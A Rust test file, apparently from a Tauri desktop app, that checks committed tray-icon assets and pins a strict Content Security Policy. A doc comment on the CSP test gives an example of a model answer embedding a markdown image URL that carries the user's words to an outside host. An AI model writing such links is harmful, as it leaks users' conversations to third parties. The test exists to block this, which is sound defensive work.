//! The wing frames and tray icons are generated once (tools/wing/tray.sh) and committed.
use std::path::PathBuf;

fn assets() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../assets/wing")
}

#[test]
fn frames_json_has_eight_flight_frames() {
    let text = std::fs::read_to_string(assets().join("frames.json")).unwrap();
    let v: serde_json::Value = serde_json::from_str(&text).unwrap();
    for k in 1..=8 {
        let f = &v[k.to_string()];
        assert!(
            f["dy"].is_number() && f["rot"].is_number(),
            "frame {k} missing"
        );
    }
}

#[test]
fn tray_icons_exist_at_44_pixels() {
    let mut names = vec!["still".to_string()];
    names.extend((1..=8).map(|k| k.to_string()));
    for n in names {
        for variant in ["", "-dark"] {
            let p = assets().join(format!("tray-{n}{variant}.png"));
            let b = std::fs::read(&p).unwrap_or_else(|_| panic!("{} missing", p.display()));
            assert_eq!(&b[1..4], b"PNG");
            let w = u32::from_be_bytes(b[16..20].try_into().unwrap());
            let h = u32::from_be_bytes(b[20..24].try_into().unwrap());
            assert_eq!((w, h), (44, 44), "{}", p.display());
        }
    }
}

/// Answers are text, but a model could still write `![x](https://site/?q=what-you-said)`:
/// the CSP is what keeps that picture, and any other request, from leaving the computer.
#[test]
fn csp_blocks_remote_images_and_connections() {
    let conf = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tauri.conf.json");
    let v: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(conf).unwrap()).unwrap();
    let csp = v["app"]["security"]["csp"].as_str().unwrap();
    assert_eq!(
        csp,
        "default-src 'self'; style-src 'self'; font-src 'self'; img-src 'self' data:; script-src 'self'; connect-src ipc: http://ipc.localhost"
    );
    let rules: Vec<&str> = csp.split(';').map(str::trim).collect();
    assert!(rules.contains(&"img-src 'self' data:"));
    assert!(rules.contains(&"connect-src ipc: http://ipc.localhost"));
    for r in &rules {
        for word in r.split_whitespace().skip(1) {
            assert!(
                !matches!(word, "http:" | "https:"),
                "no scheme wildcard: {r}"
            );
            assert!(word != "data:" || r.starts_with("img-src"), "{r}");
            assert!(!word.contains('*'), "no wildcard: {r}");
        }
    }
}
